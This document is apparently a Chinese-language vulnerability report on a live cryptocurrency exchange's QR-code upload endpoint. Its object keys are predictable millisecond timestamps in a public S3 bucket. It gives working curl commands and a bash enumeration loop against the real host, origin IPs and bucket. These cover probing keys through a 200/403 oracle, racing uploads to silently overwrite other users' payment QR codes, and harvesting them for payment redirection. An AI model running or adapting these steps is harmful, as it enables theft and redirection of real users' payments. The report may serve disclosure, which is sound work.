# zke.com /fe-ex-api/common/upload_qrcode 对象键可预测 → 租户内枚举 + 同毫秒静默覆盖

## 0. 原理与前提

- 接口：`POST https://www.zke.com/fe-ex-api/common/upload_qrcode`
- 前端消费点：SPA chunk（实测 `i493/chunks/1728.09e6e06d.js`，`editPayment` / `fieldType=3`）里 `c-imageUpload url:"common/upload_qrcode"`，上传结果直接作为支付方式二维码 `imgSrc` 展示。
- 服务端把文件写入**公有桶** `saas2-s3-public-01`（`s3.ap-northeast-1.amazonaws.com`），返回：
  ```json
  {"code":"0","msg":"Success","data":{
    "filename":"1714/common/image/1795011743968.png",
    "base_image_url":"https://saas2-s3-public-01.s3.ap-northeast-1.amazonaws.com/"}}
  ```
- 对象键 = `<companyId>/common/image/<服务器 epoch 毫秒>.<ext>`
  - **不含 uid**、**不含随机段**；
  - 同一租户（companyId）所有账号共用一个**单调递增的毫秒命名空间**；
  - 因此可预测、可枚举，且同毫秒必撞键。

前置：
1. 任一已注册普通用户（同租户）的 `exchange-token`（64 位 hex，请求头，不需要 Cookie）。
2. multipart：图片字段 `file`，`type=image/png`，普通字段 `name=qrCode`。
3. 读取侧零凭据（公有桶）。

## 1. 判键格式：键里有没有 uid

```bash
H=https://www.zke.com
ORIGIN=<源站IP>            # 实测 13.113.110.183（备 54.249.91.39）
R="--resolve www.zke.com:443:$ORIGIN"
UA='Mozilla/5.0 ...'

# 账号 A 上传
curl -sS $R --noproxy '*' -A "$UA" \
  -H "Origin: $H" -H 'exchange-token: <TOKEN_A>' \
  -F 'file=@qa.png;type=image/png;filename=qa.png' -F 'name=qrCode' \
  "$H/fe-ex-api/common/upload_qrcode"

# 账号 B（同一 companyId）上传
curl -sS $R --noproxy '*' -A "$UA" \
  -H "Origin: $H" -H 'exchange-token: <TOKEN_B>' \
  -F 'file=@qb.png;type=image/png;filename=qb.png' -F 'name=qrCode' \
  "$H/fe-ex-api/common/upload_qrcode"
```

判据：两次回包 `data.filename` 形如 `1714/common/image/1795011743968.png`、`1714/common/image/1795011745243.png` —— 前缀相同、只有毫秒不同，**没有 uid 段**。

## 2. 匿名可读 + 存在性 oracle（200 / 403）

```bash
B=https://saas2-s3-public-01.s3.ap-northeast-1.amazonaws.com
# 存在的键
curl -sS --noproxy '*' -D - -o got.png "$B/1714/common/image/1795011743968.png"
#   → HTTP/1.1 200 OK, Content-Length: 70, Content-Type: application/octet-stream
# 不存在的键（同前缀、未来毫秒 / 远古毫秒做对照）
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' "$B/1714/common/image/1795011743999.png"   # 403
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' "$B/1714/common/image/1700000000000.png"   # 403
```

判据：**200 = 键存在（可读）**，**403 = 键不存在**。无任何凭据即可读 ⇒ 收款二维码可被动枚举。
注意：桶没有 ListBucket 权限（`/?list-type=2` 不成立），只能靠 200/403 盲扫键空间。

## 3. 同毫秒跨账号静默覆盖

```bash
# 两账号各并发 N 次上传（xargs -P 或 python ThreadPool），记录每次回包 filename
# 具体实现见原始产物：/opt/artex/data/tasks/11/i5740/qr_collision2.json
```

判据：
1. 同一毫秒的键会**同时**作为两个不同 uid 的回包出现（实测并发 200 次出现 10 次重复键）；
2. 匿名 GET 该键 → 200，带 `x-amz-version-id`，但**无权限读旧版本**；
3. 回读字节的 md5 只等于**后写者**的图 ⇒ 先写者的二维码已丢失。

实测样本：键 `1714/common/image/1795012017271.png` 的 code 0 回包同时返给 uid 35517373(App) 与 uid 35517667(web)，匿名回读 md5 与 App 侧 `qa.png` 一致，web 侧上传被静默覆盖。

## 4. 枚举他人收款二维码

键空间是**单调毫秒**，因此：

```bash
# 已知任意一次自己的上传时间 T（毫秒），他人上传的高频窗口 → 在 T±窗口 内扫
for ms in $(seq $((T-3600000)) 1 $((T+3600000))); do
  code=$(curl -sS --noproxy '*' -o /dev/null -w '%{http_code}' -I \
    "$B/1714/common/image/$ms.png")
  [ "$code" = 200 ] && echo "HIT $ms"
done
```

优化要点：
- 收款二维码上传稀疏 → 先小范围（自己上传前后 ±1h，步长 1ms）验证 oracle，再按毫秒 / 秒级跳步扩大；
- 命中 200 后拉全图，扫码即得他人收款地址 → 支付重定向面；
- 并发扫注意别把目标打出频控（S3 侧按 503 SlowDown 退避）。

## 5. 复现失败的常见原因

- **跨租户**：键首段是 companyId，换租户扫彼此的键必然全 403。必须先确认两账号同 companyId（`GET /fe-co-api/get_user_info?originUid=<uid>&companyId=<cid>` → code 0）。
- **代理**：本机挂系统代理/TUN 时未加 `--noproxy '*'`，会拿到代理页或 TLS 失败，得出「403 全灭」的假阴性；边缘层需 `--resolve` 钉源站并保留 Host。
- **上传被改写**：若上传链路有缩图/转码，回读 Content-Length 与原图不同，md5 对比会误判「覆盖失败」；先比对 Content-Length 与内容特征。
- **过期键**：旧键可能被生命周期策略清理，扫历史窗口时以「刚上传的那个键」做正样本对照，否则 oracle 失效也无法察觉。
- **版本读权限**：`x-amz-version-id` 只说明覆盖发生过，不代表能读旧版本（实测读旧版本 403），不要把它当成「可恢复」。